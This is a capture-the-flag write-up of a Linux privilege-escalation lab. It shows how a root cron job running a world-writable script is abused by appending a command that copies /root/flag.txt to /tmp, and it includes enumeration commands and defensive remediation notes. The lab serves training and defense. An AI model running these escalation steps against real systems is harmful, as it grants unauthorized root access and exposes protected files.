# Linux Intermediate — Level 26: Scheduled Task PrivEsc

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** Medium / 150 pts
- **Date solved:** 2026-12-02
- **Flag:** `CTF{REDACTED}` (read from the screenshot; copy from the terminal when submitting)

## Objective
Starting as the unprivileged user `student`, abuse a root cron job to read `/root/flag.txt` (which `student` cannot read). Enumerate cron, trace the scripts it runs, find a weakly-permissioned one, inject a payload, and let root execute it.

## Key concept: cron-based privilege escalation
A root cron job that executes a script a normal user can modify = that user runs code **as root**. This is the attack side of Level 23's lesson (MITRE **T1053.003: Scheduled Task/Job: Cron**).

## Trail
```
/etc/cron.d/sysmonitor_audit  (only file dated today)
  └─ "* * * * * root /opt/sysmonitor/monitor.sh"   (every minute, as root)
       └─ monitor.sh loops: for task in /opt/sysmonitor/tasks/*.sh → if executable → /bin/bash "$task"
            └─ /opt/sysmonitor/tasks/clean_tmp.sh  (-rwxrwxrwx, student: world-writable) ◀ the hole
                 └─ echo 'cat /root/flag.txt > /tmp/flag_copy.txt; chmod 644 …' >> clean_tmp.sh
                      └─ (wait 60s: root runs it) ──▶ cat /tmp/flag_copy.txt ──▶ CTF{REDACTED} 🎯
  (pwn.sh in the tasks dir ✗ folder is root-only: edit the existing world-writable script instead)
```

## Enumeration

| Command | Finding |
|---|---|
| `cat README.txt` | Start as `student`; get `/root/flag.txt` via the background tasks |
| `ls -la /etc/cron.d/` | `sysmonitor_audit` is the only recently-dated file |
| `cat /etc/cron.d/sysmonitor_audit` | `* * * * * root /opt/sysmonitor/monitor.sh` |
| `cat /opt/sysmonitor/monitor.sh` | Loops over `/opt/sysmonitor/tasks/*.sh` and runs each executable one as root |
| `ls -la /opt/sysmonitor/tasks/` | `-rwxrwxrwx 1 student student … clean_tmp.sh` (world-writable) |
| `ls -ld /opt/sysmonitor/tasks/` | `drwxr-xr-x root root` → can't create new files, but **can edit** clean_tmp.sh |

## Exploitation
```bash
# Append the payload to the world-writable script that root runs each minute
echo 'cat /root/flag.txt > /tmp/flag_copy.txt; chmod 644 /tmp/flag_copy.txt' \
     >> /opt/sysmonitor/tasks/clean_tmp.sh

# Wait ~60s for root's cron to run it, then read the copy
cat /tmp/flag_copy.txt      # → CTF{REDACTED}
```
`>>` appends (never `>`, which would wipe the script). The payload runs as root, so it can read `/root/flag.txt` and drop a world-readable copy in `/tmp`.

### Evidence
![monitor.sh loops over /opt/sysmonitor/tasks/*.sh and runs each as root](screenshots/linux-intermediate-level-26-script.png)
![append payload to clean_tmp.sh, wait, cat /tmp/flag_copy.txt → flag](screenshots/linux-intermediate-level-26-flag.png)

## Mistakes made (and lessons)
- First tried to **create** `pwn.sh` in the tasks dir → Permission denied (dir is `root:root 755`). The README said "inject into weakly-permissioned **tasks**", i.e. edit the existing writable script, not create a new one.
- `cat /etc/cron.d/ sysmonitor_audit` with a stray space → two errors (dir + missing file). No space.
- The flag file was absent on the first `cat`: root's cron hadn't fired yet. Wait for the next minute.

## Takeaways
- Privesc enumeration: check cron (`/etc/cron*`), then world-writable files run by root: `find / -writable -type f 2>/dev/null`, `find / -perm -4000 2>/dev/null` (SUID).
- `>>` append vs `>` overwrite; keep the script executable (`-x`) or root's loop skips it.
- Security angle (blue team): the root cause is a **world-writable script executed by root** (CWE-732). Defenders fix permissions (`chmod 755`, correct ownership), run cron scripts from root-only directories, and monitor those paths with **FIM (Wazuh)**. Detection: alert on writes to `/opt/sysmonitor/tasks/*` and on cron children spawning `cat /root/*` or shells (T1053.003).
